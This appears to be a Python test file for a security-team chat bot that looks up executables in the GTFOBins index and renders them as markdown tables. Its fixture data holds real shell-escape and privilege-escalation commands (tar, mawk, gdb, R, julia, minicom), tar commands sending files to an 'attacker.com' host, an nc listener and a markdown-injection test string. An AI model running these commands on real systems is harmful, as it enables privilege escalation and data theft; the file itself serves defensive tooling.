"""gtfobins reads the index at gtfobins.org/api.json, keeps it in a cache file, and answers from it."""

import copy
import importlib
import json
import logging
import sys
import tempfile
import types
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.append(str(REPO_ROOT))

from matterbot_structured import to_legacy, validate_structured  # noqa: E402

URL = 'https://gtfobins.org/api.json'
# What https://gtfobins.github.io/gtfobins.json, the address the module used to read, answers now.
GONE = ValueError('Expecting value: line 1 column 1 (char 0)')
# The layout that address had: an executable at the top, a description beside its functions.
OLD_CACHE = {'tar': {'description': None, 'functions': {'shell': [{'code': 'tar cf /dev/null'}]}}}
HOSTILE = '`ZQ1` @all [p](https://evil.example/p) ZQ2|ZQ3\nZQ4'
# The note of a shell whose SUID context uses the system shell, as it renders (CONTEXT_EXTRA, at the end).
SUID_SHELL = ('`SUID: This executable runs commands using the system shell, e.g., via functions like system, '
              'so it only works for distributions where the shell does not drop SUID privileges.` |')


class FakeResponse(object):
    def __init__(self, payload, status_code=200):
        self.payload = payload
        self.status_code = status_code

    def json(self):
        if isinstance(self.payload, Exception):
            raise self.payload
        return self.payload

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False


class GtfobinsTests(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.dir.cleanup)
        self.cache = Path(self.dir.name) / 'gtfobins.json'
        self.sent = []
        self.answer = (200, INDEX)
        real = sys.modules.get('requests')
        fake = types.ModuleType('requests')

        def get(url, headers=None, timeout=None, allow_redirects=True):
            self.sent.append((url, allow_redirects))
            if isinstance(self.answer, Exception):
                raise self.answer
            return FakeResponse(self.answer[1], self.answer[0])
        fake.get = get
        sys.modules['requests'] = fake
        sys.modules.pop('commands.gtfobins.command', None)
        self.command = importlib.import_module('commands.gtfobins.command')
        self.command.settings.CACHE = str(self.cache)

        def restore():
            sys.modules.pop('commands.gtfobins.command', None)
            if real is not None:
                sys.modules['requests'] = real
            else:
                del sys.modules['requests']
        self.addCleanup(restore)
        # The failures below are provoked: keep their log lines out of the test output.
        logging.disable(logging.CRITICAL)
        self.addCleanup(logging.disable, logging.NOTSET)

    def _result(self, name, bind='@gtfobins'):
        return self.command.process(bind, 'soc', 'alice', [name], [], None)

    def _text(self, name, bind='@gtfobins'):
        result = self._result(name, bind)
        if 'source' in result:
            self.assertEqual(validate_structured(result), [])
        return '\n'.join(message['text'] for message in to_legacy(result)['messages'])

    def _cached(self, index):
        self.cache.write_text(json.dumps(index))


class DownloadTests(GtfobinsTests):
    def test_the_default_address_is_the_one_that_answers(self):
        self.assertEqual(self.command.settings.APIURL['gtfobins']['url'], URL)

    def test_the_first_lookup_downloads_the_index_and_the_next_reads_the_cache(self):
        self.assertIn('| **Executable** | `tar` |', self._text('tar'))
        self.assertEqual(self.sent, [(URL, False)])
        self.assertEqual(json.loads(self.cache.read_text()), INDEX)
        self.assertIn('| **Executable** | `gdb` |', self._text('gdb'))
        self.assertEqual(len(self.sent), 1)

    def test_a_cache_in_the_old_layout_is_replaced_instead_of_read(self):
        self._cached(OLD_CACHE)
        self.assertIn('| **Executable** | `tar` |', self._text('tar'))
        self.assertEqual(len(self.sent), 1)
        self.assertEqual(json.loads(self.cache.read_text()), INDEX)

    def test_rebuildcache_downloads_again_and_says_how_much_it_got(self):
        self._cached(INDEX)
        self.assertEqual(self._text('rebuildcache'), 'GTFOBins cache rebuilt: 7 executables.')
        self.assertEqual(len(self.sent), 1)

    def test_an_answer_that_is_not_the_index_gets_a_reply_and_leaves_the_cache_alone(self):
        failed = 'The GTFOBins index could not be downloaded; see the bot log for details.'
        for answer in ((404, GONE), (200, GONE), (200, {}), (200, []), (200, OLD_CACHE), (500, INDEX)):
            with self.subTest(answer=answer):
                self.answer = answer
                self._cached(INDEX)
                self.assertEqual(self._text('rebuildcache'), failed)
                self.assertEqual(json.loads(self.cache.read_text()), INDEX)
                self.cache.unlink()
                self.assertEqual(self._text('tar'), failed)
                self.assertFalse(self.cache.exists())

    def test_a_request_that_raises_gets_a_reply_without_the_exception_text(self):
        self.answer = OSError('GET https://gtfobins.org/api.json?key=SECRET refused')
        self.assertEqual(self._text('tar'), 'The GTFOBins lookup failed; see the bot log for details.')

    def test_the_shared_bind_stays_silent_when_the_index_cannot_be_had(self):
        for answer in ((404, GONE), OSError('refused')):
            with self.subTest(answer=answer):
                self.answer = answer
                self.assertEqual(self._result('8.8.8.8', '@ioc'), {'messages': []})
                self.assertEqual(self._result('tar', '@ioc'), {'messages': []})


class LookupTests(GtfobinsTests):
    def setUp(self):
        super().setUp()
        self._cached(INDEX)

    def test_an_executable_shows_its_functions_and_one_row_per_command(self):
        text = self._text('tar')
        self.assertTrue(text.startswith('**GTFOBins**\n\n'))
        self.assertIn('| **Functions** | `Download, File read, File write, Shell, Upload` |', text)
        self.assertIn('| **Page** | [GTFOBins: tar](https://gtfobins.org/gtfobins/tar/) |', text)
        self.assertIn('#### Commands\n\n| Function | Context | Command | Note |', text)
        rows = [line for line in text.split('\n') if line.startswith('| `')]
        self.assertEqual(len(rows), 9)
        self.assertEqual(rows[0], '| `Download` | `Sudo, SUID, Unprivileged` | '
                                  '`tar xvf user@attacker.com:/path/to/input-file.tar --rsh-command=/bin/ssh` | '
                                  '`Version requirements: GNU. The attacker box must have the rmt utility installed.` |')
        self.assertIn('| `Shell` | `Sudo, SUID, Unprivileged` | '
                      '`tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` | '
                      '`SUID: This executable runs commands using the system shell, e.g., via functions like system, '
                      'so it only works for distributions where the shell does not drop SUID privileges.` |', rows)
        self.assertEqual(self.sent, [])

    def test_what_the_attackers_side_runs_gets_a_row(self):
        rows = [line for line in self._text('tar').split('\n') if line.startswith('| `')]
        self.assertEqual(rows[1], '| `Download` | `Sender` | - | '
                                  '`An SSH server can be used on the attacker box to send the data.` |')
        self.assertEqual(rows[-1], '| `Upload` | `Receiver` | - | '
                                   '`An SSH server can be used on the attacker box to receive the data.` |')

    def test_what_the_page_says_beside_a_command_is_in_the_note(self):
        # Shaped as the index has them: a listener by name or one of the example's own, and the properties.
        demo = {'functions': {
            'reverse-shell': [{'code': 'demo --connect attacker.example:12345', 'contexts': {'unprivileged': None},
                               'blind': True, 'tty': False, 'listener': 'tcp-server'},
                              {'code': 'demo --tunnel', 'contexts': {'unprivileged': None}, 'binary': True,
                               'listener': {'comment': 'Open the tunnel page.'}}],
            'file-read': [{'code': 'demo /path/to/input-file', 'contexts': {'sudo': None}, 'binary': False,
                           'version': 'Some older version is required.'}]}}
        self._cached(dict(INDEX, executables={'demo': demo}))
        rows = [line for line in self._text('demo').split('\n') if line.startswith('| `')]
        self.assertEqual(rows, [
            '| `Reverse shell` | `Unprivileged` | `demo --connect attacker.example:12345` | `The commands are '
            'executed but their output is hidden from the attacker. The spawned shell is just a dummy REPL that can '
            'only run simple terminal commands.` |',
            '| `Reverse shell` | `Listener` | `nc -l -p 12345` | '
            '`A TCP server can be used on the attacker box to receive the shell.` |',
            '| `Reverse shell` | `Unprivileged` | `demo --tunnel` | - |',
            '| `Reverse shell` | `Listener` | - | `Open the tunnel page.` |',
            '| `File read` | `Sudo` | `demo /path/to/input-file` | `Version requirements: Some older version is '
            'required. The content is corrupted or otherwise altered by the process, thus it might not be suitable '
            'for handling arbitrary binary data.` |'])

    def test_a_command_of_several_lines_is_one_line(self):
        self.assertIn('`echo DATA >/path/to/temp-file; tar cf /path/to/temp-file.tar /path/to/temp-file; '
                      'tar Pxf /path/to/temp-file.tar --xform s@.*@/path/to/output-file@`', self._text('tar'))

    def test_an_alias_shows_the_executable_it_stands_for(self):
        text = self._text('awk')
        self.assertIn('| **Executable** | `awk` |\n| **Alias of** | `mawk` |', text)
        self.assertIn('[GTFOBins: mawk](https://gtfobins.org/gtfobins/mawk/)', text)
        self.assertIn("""| `Shell` | `Sudo, SUID, Unprivileged` | `mawk 'BEGIN {system("/bin/sh")}'` | """ + SUID_SHELL, text)

    def test_a_name_is_found_whatever_its_case(self):
        for name in ('R', 'r', 'TAR'):
            with self.subTest(name=name):
                self.assertIn('| **Executable** | `%s` |' % ('R' if name != 'TAR' else 'tar'), self._text(name))

    def test_a_context_with_a_command_of_its_own_gets_its_own_row(self):
        text = self._text('gdb')
        self.assertIn("| `Shell` | `Sudo, SUID, Unprivileged` | `gdb -nx -ex '!/bin/sh' -ex quit` | " + SUID_SHELL, text)
        self.assertIn("| `Shell` | `Capabilities (CAP_SETUID)` | "
                      "`gdb -nx -ex 'python import os; os.setuid(0)' -ex '!/bin/sh' -ex quit` | - |", text)
        self.assertIn('`Inherits the functions of python. This allows to run Python code (...).`', text)

    def test_a_context_with_a_comment_of_its_own_shows_that_one(self):
        rows = [line for line in self._text('minicom').split('\n') if line.startswith('| `Shell` | `SUID`')]
        self.assertEqual(len(rows), 1)
        self.assertIn('type /bin/sh -p, then Enter', rows[0])
        self.assertEqual(rows[0].count('Start the following command'), 1)

    def test_a_command_with_backticks_says_that_they_are_not_shown(self):
        text = self._text('julia')
        self.assertIn("| `Shell` | `Sudo, Unprivileged` | `julia -e 'run(/bin/sh)'` | "
                      "`This command has backticks that are not shown here; the page has the exact text.` |", text)

    def test_a_context_with_a_command_of_its_own_keeps_its_remark(self):
        self.assertIn("| `Shell` | `SUID` | `julia -e 'run(/bin/sh -p)'` | `SUID: This executable runs commands "
                      "directly, e.g., via functions like exec, remember to omit the -p argument of every /bin/sh "
                      "invocation for distributions where the default shell does not drop SUID privileges. This "
                      "command has backticks that are not shown here; the page has the exact text.` |",
                      self._text('julia'))

    def test_a_name_gtfobins_does_not_have_gets_a_reply_on_its_own_bind_only(self):
        self.assertEqual(self._text('nosuchtool'), '`nosuchtool` is not in GTFOBins.')
        self.assertEqual(self._result('nosuchtool', '@ioc'), {'messages': []})
        self.assertEqual(self._result('8.8.8.8', '@ioc'), {'messages': []})
        self.assertEqual(self._text('`@all`\n'), '`@all` is not in GTFOBins.')

    def test_nothing_asked_is_nothing_posted(self):
        self.assertEqual(self.command.process('@gtfobins', 'soc', 'alice', [], [], None), {'messages': []})
        self.assertEqual(self._result('``'), {'messages': []})

    def test_text_from_the_index_cannot_leave_its_code_span(self):
        def strings(node, path=()):
            if isinstance(node, dict):
                for key, value in node.items():
                    yield from strings(value, path + (key,))
            elif isinstance(node, list):
                for position, value in enumerate(node):
                    yield from strings(value, path + (position,))
            elif isinstance(node, str):
                yield path

        reached = 0
        for path in list(strings(INDEX)):
            index = copy.deepcopy(INDEX)
            node = index
            for key in path[:-1]:
                node = node[key]
            node[path[-1]] = HOSTILE
            self._cached(index)
            for name in ('tar', 'awk', 'gdb', 'minicom'):
                text = self._text(name)
                if 'ZQ1' not in text:
                    continue
                reached += 1
                for line in text.split('\n'):
                    outside = ''.join(line.split('`')[0::2])
                    self.assertNotIn('@all', outside, path)
                    self.assertNotIn('evil.example', outside, path)
                    self.assertFalse(line.startswith('ZQ4'), path)
                    if line.startswith('| `'):
                        self.assertEqual(line.count(' | '), 3, path)
        self.assertGreater(reached, 20)


# Recorded from https://gtfobins.org/api.json on 2026-12-12: seven of its 478 executables as they are (julia with
# its shell function only), and the labels of its functions and contexts without their descriptions.
INDEX = {'functions': {'shell': {'label': 'Shell'},
               'command': {'label': 'Command'},
               'reverse-shell': {'label': 'Reverse shell'},
               'bind-shell': {'label': 'Bind shell'},
               'file-write': {'label': 'File write'},
               'file-read': {'label': 'File read'},
               'upload': {'label': 'Upload'},
               'download': {'label': 'Download'},
               'library-load': {'label': 'Library load'},
               'privilege-escalation': {'label': 'Privilege escalation'},
               'inherit': {'label': 'Inherit'}},
 'contexts': {'unprivileged': {'label': 'Unprivileged'},
              'sudo': {'label': 'Sudo'},
              'suid': {'label': 'SUID'},
              'capabilities': {'label': 'Capabilities'}},
 'executables': {'tar': {'functions': {'download': [{'code': 'tar xvf user@attacker.com:/path/to/input-file.tar '
                                                             '--rsh-command=/bin/ssh',
                                                     'comment': 'The attacker box must have the `rmt` utility '
                                                                'installed.',
                                                     'contexts': {'sudo': None, 'suid': None, 'unprivileged': None},
                                                     'sender': 'ssh-server',
                                                     'version': 'GNU'}],
                                       'file-read': [{'code': "tar cf /dev/stdout /path/to/input-file -I 'tar xO'",
                                                      'comment': 'The file is read then passed to the specified '
                                                                 'command (e.g., `tar xO`) via standard input.',
                                                      'contexts': {'sudo': None,
                                                                   'suid': None,
                                                                   'unprivileged': None},
                                                      'version': 'GNU'}],
                                       'file-write': [{'code': 'echo DATA >/path/to/temp-file\n'
                                                               'tar cf /path/to/temp-file.tar /path/to/temp-file\n'
                                                               'tar Pxf /path/to/temp-file.tar --xform '
                                                               's@.*@/path/to/output-file@',
                                                       'comment': 'The archive can also be prepared offline then '
                                                                  'uploaded to the target.',
                                                       'contexts': {'sudo': None,
                                                                    'suid': None,
                                                                    'unprivileged': None},
                                                       'version': 'GNU'}],
                                       'shell': [{'code': 'tar cf /dev/null /dev/null --checkpoint=1 '
                                                          '--checkpoint-action=exec=/bin/sh',
                                                  'contexts': {'sudo': None,
                                                               'suid': {'shell': True},
                                                               'unprivileged': None}},
                                                 {'code': 'tar xf /dev/null -I \'/bin/sh -c "/bin/sh 0<&2 1>&2"\'',
                                                  'contexts': {'sudo': None,
                                                               'suid': {'code': "tar xf /dev/null -I '/bin/sh -c "
                                                                                '"/bin/sh 0<&2 1>&2"\'',
                                                                        'shell': False},
                                                               'unprivileged': None},
                                                  'version': 'GNU'},
                                                 {'code': "echo '/bin/sh 0<&1' >/path/to/temp-file\n"
                                                          'tar cf /path/to/temp-file.tar /path/to/temp-file\n'
                                                          'tar xf /path/to/temp-file.tar --to-command /bin/sh',
                                                  'comment': 'The archive can also be prepared offline then '
                                                             'uploaded to the target.',
                                                  'contexts': {'sudo': None, 'suid': None, 'unprivileged': None},
                                                  'version': 'GNU'}],
                                       'upload': [{'code': 'tar cvf user@attacker.com:/path/to/output-file '
                                                           '/path/to/input-file --rsh-command=/bin/ssh',
                                                   'comment': 'The attacker box must have the `rmt` utility '
                                                              'installed.',
                                                   'contexts': {'sudo': None, 'suid': None, 'unprivileged': None},
                                                   'receiver': 'ssh-server',
                                                   'version': 'GNU'}]}},
                 'awk': {'alias': 'mawk'},
                 'mawk': {'functions': {'file-read': [{'code': "mawk '//' /path/to/input-file",
                                                       'contexts': {'sudo': None,
                                                                    'suid': None,
                                                                    'unprivileged': None}}],
                                        'file-write': [{'code': 'mawk \'BEGIN { print "DATA" > '
                                                                '"/path/to/output-file" }\'',
                                                        'contexts': {'sudo': None,
                                                                     'suid': None,
                                                                     'unprivileged': None}}],
                                        'shell': [{'code': 'mawk \'BEGIN {system("/bin/sh")}\'',
                                                   'contexts': {'sudo': None,
                                                                'suid': {'shell': True},
                                                                'unprivileged': None}}]}},
                 'gdb': {'functions': {'file-write': [{'code': "gdb -nx -ex 'dump value /path/to/output-file "
                                                               '"DATA"\' -ex quit',
                                                       'contexts': {'sudo': None,
                                                                    'suid': None,
                                                                    'unprivileged': None}}],
                                       'inherit': [{'code': "gdb -nx -ex 'python ...' -ex quit",
                                                    'comment': 'This allows to run Python code (`...`).',
                                                    'contexts': {'sudo': None, 'suid': None, 'unprivileged': None},
                                                    'from': 'python'}],
                                       'shell': [{'code': "gdb -nx -ex '!/bin/sh' -ex quit",
                                                  'contexts': {'capabilities': {'code': "gdb -nx -ex 'python "
                                                                                        "import os; os.setuid(0)' "
                                                                                        "-ex '!/bin/sh' -ex quit",
                                                                                'list': ['CAP_SETUID']},
                                                               'sudo': None,
                                                               'suid': {'shell': True},
                                                               'unprivileged': None}}]}},
                 'R': {'functions': {'shell': [{'code': 'R --no-save -e \'system("/bin/sh")\'',
                                                'contexts': {'sudo': None,
                                                             'suid': {'shell': True},
                                                             'unprivileged': None}}]}},
                 'julia': {'functions': {'shell': [{'code': "julia -e 'run(`/bin/sh`)'",
                                                    'contexts': {'sudo': None,
                                                                 'suid': {'code': "julia -e 'run(`/bin/sh -p`)'",
                                                                          'shell': False},
                                                                 'unprivileged': None}}]}},
                 'minicom': {'comment': 'Note that in some versions, `Meta-Z` is used in place of `Ctrl-A`.',
                             'functions': {'shell': [{'code': 'minicom -D /dev/null',
                                                      'comment': 'Start the following command to open the TUI '
                                                                 'interface, then:\n'
                                                                 '\n'
                                                                 '1. press `Ctrl-A o` and select `Filenames and '
                                                                 'paths`;\n'
                                                                 '2. press `e`, type `/bin/sh`, then `Enter`;\n'
                                                                 '3. Press `Esc` twice;\n'
                                                                 '4. Press `Ctrl-A k` to drop the shell.\n'
                                                                 '\n'
                                                                 'After the shell, exit with `Ctrl-A x`.',
                                                      'contexts': {'sudo': None,
                                                                   'suid': {'comment': 'Start the following '
                                                                                       'command to open the TUI '
                                                                                       'interface, then:\n'
                                                                                       '\n'
                                                                                       '1. press `Ctrl-A o` and '
                                                                                       'select `Filenames and '
                                                                                       'paths`;\n'
                                                                                       '2. press `e`, type '
                                                                                       '`/bin/sh -p`, then '
                                                                                       '`Enter`;\n'
                                                                                       '3. Press `Esc` twice;\n'
                                                                                       '4. Press `Ctrl-A k` to '
                                                                                       'drop the shell.\n'
                                                                                       '\n'
                                                                                       'After the shell, exit with '
                                                                                       '`Ctrl-A x`.'},
                                                                   'unprivileged': None}},
                                                     {'code': "echo '! exec /bin/sh </dev/tty 1>/dev/tty "
                                                              "2>/dev/tty' >/path/to/temp-file\n"
                                                              'minicom -D /dev/null -S /path/to/temp-file\n'
                                                              'reset^J',
                                                      'comment': 'After the shell, exit with `Ctrl-A x`.',
                                                      'contexts': {'sudo': None,
                                                                   'suid': {'shell': True},
                                                                   'unprivileged': None}}]}}}}

# And, from the same answer, the explanations (`extra`) the module shows beside a command: the sender and
# receiver of tar's download and upload, the SUID shell, and three that the executables above do not use.
FUNCTION_EXTRA = {
    'download': {'sender': {'ssh-server': {'comment': 'An SSH server can be used on the attacker box to send '
                                                      'the data.'}}},
    'file-read': {'binary': {'false': 'The content is corrupted or otherwise altered by the process, thus it '
                                      'might not be suitable for handling arbitrary binary data.'}},
    'reverse-shell': {'blind': {'true': 'The commands are executed but their output is hidden from the '
                                        'attacker.'},
                      'listener': {'tcp-server': {'code': 'nc -l -p 12345',
                                                  'comment': 'A TCP server can be used on the attacker box to '
                                                             'receive the shell.'}},
                      'tty': {'false': 'The spawned shell is just a dummy REPL that can only run simple '
                                       'terminal commands.'}},
    'upload': {'receiver': {'ssh-server': {'comment': 'An SSH server can be used on the attacker box to receive '
                                                      'the data.'}}},
}
CONTEXT_EXTRA = {
    'suid': {'shell': {'false': 'This executable runs commands directly, e.g., via functions like `exec`, '
                                'remember to omit the `-p` argument of every `/bin/sh` invocation for '
                                'distributions where the default shell does not drop SUID privileges.',
                       'true': 'This executable runs commands using the system shell, e.g., via functions like '
                               '`system`, so it only works for distributions where the shell does not drop SUID '
                               'privileges.'}},
}
for _name, _extra in FUNCTION_EXTRA.items():
    INDEX['functions'][_name]['extra'] = _extra
for _name, _extra in CONTEXT_EXTRA.items():
    INDEX['contexts'][_name]['extra'] = _extra


if __name__ == '__main__':
    unittest.main()
